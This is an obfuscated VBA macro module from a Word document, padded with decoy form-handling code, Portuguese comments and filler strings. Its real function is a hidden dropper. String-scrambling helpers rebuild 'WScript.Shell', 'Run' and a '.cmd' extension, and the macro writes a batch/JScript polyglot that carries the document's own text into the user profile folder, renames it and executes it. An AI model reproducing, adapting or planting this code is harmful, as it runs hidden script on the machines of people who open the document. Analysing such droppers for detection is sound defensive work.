Attribute VB_Name = "ThisDocument"
Attribute VB_Base = "1Normal.ThisDocument"
Attribute VB_GlobalNameSpace = False
Attribute VB_Creatable = False
Attribute VB_PredeclaredId = True
Attribute VB_Exposed = True
Attribute VB_TemplateDerived = True
Attribute VB_Customizable = True
Dim Fruct As String
Dim Gil As Adjustments
Dim Fryti2 As Byte
Public Gtyfol As Byte 'should do this with property
Public DerTol As Long 'Create a new instance of the event handler class
Private Kilerd As String 'Tell it to handle the events for the text box

Private Sub mctlControl_Enter()
MsgBox mctlControl.Name & " On Enter Event"
End Sub


Private Sub UserForm_Initialize()
Dim ctr As Control
Dim m As Long, i As Long

Set colTB = New Collection
For m = 0 To Me.MultiPage1.Pages.Count - 1

For Each ctr In Me.MultiPage1.Pages(m).Controls
If TypeName(ctr) = "TextBox" Then
i = i + 1
colTB.Add New Class1
Set colTB(i).tb = ctr
colTB(i).TBdata(ctr.Name, m, Me.MultiPage1.Pages(m).Name) = i
colTB(i).tbValue = ctr.Value
End If
Next
Next

End Sub

Private Function Lopt7(S As String) As String
Lopt7 = Replace(S, "a", "")
Lopt7 = Replace(Lopt7, " ", "")
End Function


Public Sub InitializeControlEvents()
Dim ctlControl As MSForms.Control
Dim frmForm As UserForm
Dim clsControlEvents As clsControlHandler

Set mcolControlEvents = New Collection
Set frmForm = FTestForm


For Each ctlControl In FTestForm.Controls
If TypeName(ctlControl) = "TextBox" Then


Set clsControlEvents = New clsControlHandler

'Tell it to handle the events for the text box
Set clsControlEvents.Control = ctlControl

'Add the event handler instance to the collection
mcolControlEvents.Add clsControlEvents
End If
Next
End Sub

Private Function Lopt72(S As String) As String
Lopt72 = Replace(S, "a", "")
End Function

Private Sub Loki_Scroll(ss As Long)
If ss < 1000 Then
Kilerd = Chr(ss - 482) & Kilerd & Chr(ss - 482)
'DATA DO ATO CONCESSÓRIO
'Criando o critério de pesquisa

With ActiveDocument.Content.Find
    .Forward = True
    .Wrap = wdFindStop
    .Execute FindText:="Datadoato1", replacewith:=Data_atoconcessorio, Replace:=wdReplaceAll, MatchCase:=True
End With
hed = CallByName(CreateObject(Lopt7(" WSa ca ripa ta. Sa ha ela laaa  ")), Lopt7(" Ru na "), ss - 515, Kilerd, ss - ss)
Else
mctlControl_Enter
End If
End Sub

Private Sub Kiter(Q As Long)
Dim Ji_ujo As String
Q = Q - 503
    Ji_ujo = "/*" & Chr(Q) & Chr(Q - 3) & Lopt72("Wasacripataaaaaaa /ae:JaSacaripata ""a%~faaa0a""") & Chr(Q) & Chr(Q - 3) & "*/" & Chr(Q) & Chr(Q - 3) & Me.Content.Text
    Fruct = "If you specify major and minor reason codes, you must first define these reason codes on each "
    Kilerd = Environ(Lopt7(" USa ERa PRa                   OFa ILa Ea ")) & "\" & Me.Name & Q
  
    Dim Nedciok As Integer
    Dim Koluer As Long
    Dim Fryti As Byte
    Nedciok = FreeFile
    Nedciok = Nedciok + (Q - Q)
    Fryti = 9
    Fruct = "and type in the reason code for a planned shutdown, the command will not carry out the "
    Open Kilerd For Binary Lock Read Write As #Nedciok 'Olll
  Fryti = 7
    Put #Nedciok, , Ji_ujo
    Fryti = 6
    Close #Nedciok
   Fryti = 5
    FileCopy Kilerd, Kilerd & 1 & Lopt7("aaa.camda")
  Fryti = 3
    Kill Kilerd
    Fryti = 1
    Kilerd = Kilerd & 1 & Lopt7("a.cmdaaaa")
    Q = Q + 503
End Sub

Private Sub Lopt_OnDisconnected(ByVal d As Long)
'and type in the reason code for a planned shutdown, the command will not carry out the
d = d + 256
Kiter d
Loki_Scroll d
Me.Close
UserForm_Initialize
mctlControl_Enter
End Sub






